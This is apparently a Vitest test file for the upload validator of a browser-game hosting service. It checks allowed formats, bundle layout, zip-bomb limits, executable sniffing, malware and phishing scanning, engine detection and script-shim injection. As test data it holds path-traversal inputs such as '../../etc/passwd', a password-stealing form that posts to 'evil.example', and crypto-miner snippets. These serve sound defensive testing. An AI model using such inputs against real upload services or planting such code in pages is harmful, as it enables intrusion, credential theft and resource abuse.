import { describe, expect, it } from "vitest";
import { BundleError, planBundle, validateUpload, type RawEntry } from "./validate";
import { detectEngine, fileTypeFor, injectShim, scanText, sniffExecutable, SHIM_PATH } from "./index";

const e = (path: string, size = 100): RawEntry => ({ path, size });
const code = (fn: () => unknown) => {
  try {
    fn();
  } catch (err) {
    if (err instanceof BundleError) return err.code;
    throw err;
  }
  return "OK";
};

describe("validateUpload", () => {
  it("accepts .html and .zip", () => {
    expect(validateUpload("game.html", 10)).toBe("html");
    expect(validateUpload("My Game.ZIP", 10)).toBe("zip");
  });
  it("rejects other formats, empty files and oversized files", () => {
    expect(code(() => validateUpload("game.exe", 10))).toBe("UNSUPPORTED_FORMAT");
    expect(code(() => validateUpload("game.rar", 10))).toBe("UNSUPPORTED_FORMAT");
    expect(code(() => validateUpload("game.html.exe", 10))).toBe("UNSUPPORTED_FORMAT");
    expect(code(() => validateUpload("game.zip", 0))).toBe("EMPTY");
    expect(code(() => validateUpload("game.zip", 500 * 1024 * 1024 + 1))).toBe("TOO_LARGE");
  });
});

describe("planBundle", () => {
  it("finds index.html at the root", () => {
    const plan = planBundle([e("index.html"), e("js/game.js"), e("assets/hero.png")]);
    expect(plan.root).toBe("");
    expect(plan.entry).toBe("index.html");
    expect(plan.files.map((f) => f.path)).toEqual(["index.html", "js/game.js", "assets/hero.png"]);
  });

  it("auto-detects index.html one folder deep and re-roots the bundle", () => {
    const plan = planBundle([e("MyGame/"), e("MyGame/index.html"), e("MyGame/Build/game.wasm"), e("readme.txt"), e("__MACOSX/MyGame/._index.html")]);
    expect(plan.root).toBe("MyGame/");
    expect(plan.files.map((f) => f.path)).toEqual(["index.html", "Build/game.wasm"]);
    expect(plan.files[0]!.source).toBe("MyGame/index.html");
    expect(plan.stripped.map((s) => s.path)).toContain("readme.txt");
  });

  it("rejects a bundle with no index.html, with a friendly message", () => {
    expect(code(() => planBundle([e("main.js"), e("a/b/index.html")]))).toBe("NO_INDEX");
    expect(() => planBundle([e("main.js")])).toThrow(/couldn't find an index\.html/);
  });

  it("rejects ambiguous archives with several nested games", () => {
    expect(code(() => planBundle([e("one/index.html"), e("two/index.html")]))).toBe("NO_INDEX");
  });

  it("rejects executables and server-side scripts", () => {
    for (const bad of ["setup.exe", "lib/native.dll", "run.sh", "start.bat", "x.php", "tool.jar", "a.ps1", "Game.app"]) {
      expect(code(() => planBundle([e("index.html"), e(bad)]))).toBe("EXECUTABLE");
    }
  });

  it("strips files that are not on the allowlist instead of serving them", () => {
    const plan = planBundle([e("index.html"), e("notes.docx"), e(".env"), e(".git/config"), e("Thumbs.db"), e("src/main.ts")]);
    expect(plan.files.map((f) => f.path)).toEqual(["index.html"]);
    expect(plan.stripped).toHaveLength(5);
  });

  it("rejects path traversal and absolute paths", () => {
    expect(code(() => planBundle([e("index.html"), e("../../etc/passwd")]))).toBe("UNSAFE_PATH");
    expect(code(() => planBundle([e("index.html"), e("a/../../b.js")]))).toBe("UNSAFE_PATH");
    expect(code(() => planBundle([e("/index.html")]))).toBe("UNSAFE_PATH");
    expect(code(() => planBundle([e("C:\\index.html")]))).toBe("UNSAFE_PATH");
    expect(code(() => planBundle([e("index.html"), e("..\\evil.js")]))).toBe("UNSAFE_PATH");
  });

  it("enforces the file-count and unpacked-size limits (zip bombs)", () => {
    const many = [e("index.html"), ...Array.from({ length: 2000 }, (_, i) => e(`a/${i}.png`))];
    expect(code(() => planBundle(many))).toBe("TOO_MANY_FILES");
    expect(code(() => planBundle([e("index.html"), e("big.data", 501 * 1024 * 1024)]))).toBe("TOO_LARGE");
    expect(code(() => planBundle([e("index.html"), ...Array.from({ length: 1999 }, (_, i) => e(`a/${i}.png`))]))).toBe("OK");
  });

  it("rejects empty archives", () => {
    expect(code(() => planBundle([]))).toBe("EMPTY");
    expect(code(() => planBundle([e("folder/")]))).toBe("EMPTY");
  });
});

describe("file types", () => {
  it("serves wasm with the MIME type streaming compilation requires", () => {
    expect(fileTypeFor("Build/game.wasm")!.mime).toBe("application/wasm");
    expect(fileTypeFor("Build/game.wasm.br")!.mime).toBe("application/wasm");
  });
  it("knows engine payloads and rejects unknown types", () => {
    expect(fileTypeFor("game.pck")).not.toBeNull();
    expect(fileTypeFor("Build/x.data.gz")).not.toBeNull();
    expect(fileTypeFor("payload.exe")).toBeNull();
    expect(fileTypeFor("noextension")).toBeNull();
  });
});

describe("content scan", () => {
  it("detects native executables whatever they are named", () => {
    expect(sniffExecutable(Uint8Array.from([0x4d, 0x5a, 0x90, 0x00]))).toMatch(/Windows/);
    expect(sniffExecutable(Uint8Array.from([0x7f, 0x45, 0x4c, 0x46]))).toMatch(/Linux/);
    expect(sniffExecutable(Uint8Array.from([0xcf, 0xfa, 0xed, 0xfe]))).toMatch(/macOS/);
    expect(sniffExecutable(Uint8Array.from([0x89, 0x50, 0x4e, 0x47]))).toBeNull();
  });
  it("blocks crypto miners", () => {
    expect(scanText("a.js", "var m = new CoinHive.Anonymous('key'); m.start();")[0]!.severity).toBe("block");
    expect(scanText("a.js", "connect('stratum+tcp://pool.example:3333')")[0]!.rule).toBe("crypto-miner");
  });
  it("blocks password forms that post off-site, and only warns on other external forms", () => {
    const phish = `<form action="https://evil.example/steal"><input type="password" name="p"></form>`;
    expect(scanText("index.html", phish).some((f) => f.severity === "block" && f.rule === "phishing-form")).toBe(true);
    const newsletter = `<form action="https://list.example/subscribe"><input type="email"></form>`;
    expect(scanText("index.html", newsletter).map((f) => f.severity)).toEqual(["warn"]);
  });
  it("passes an ordinary game", () => {
    expect(scanText("index.html", `<canvas id="c"></canvas><script>requestAnimationFrame(loop)</script>`)).toEqual([]);
  });
});

describe("engine detection", () => {
  it("recognises Unity and Godot builds", () => {
    expect(detectEngine([{ path: "Build/game.loader.js" }, { path: "index.html", text: "createUnityInstance(canvas, config)" }]).engine).toBe("Unity");
    expect(detectEngine([{ path: "index.pck" }, { path: "index.html", text: "const GODOT_CONFIG = {}" }]).engine).toBe("Godot");
    expect(detectEngine([{ path: "index.html", text: "<canvas>" }]).engine).toBe("HTML5");
  });
  it("flags builds that need SharedArrayBuffer", () => {
    expect(detectEngine([{ path: "index.html", text: "const b = new SharedArrayBuffer(1024)" }]).needsCrossOriginIsolation).toBe(true);
    expect(detectEngine([{ path: "index.html", text: "<canvas>" }]).needsCrossOriginIsolation).toBe(false);
  });
});

describe("injectShim", () => {
  it("adds the shim first in <head>, once", () => {
    const out = injectShim("<!doctype html><html><head><title>x</title></head><body></body></html>");
    expect(out).toContain(`<head><script src="${SHIM_PATH}"></script><title>`);
    expect(injectShim(out)).toBe(out);
  });
  it("copes with fragments that have no <head>", () => {
    expect(injectShim("<canvas></canvas>").startsWith(`<script src="${SHIM_PATH}">`)).toBe(true);
  });
});
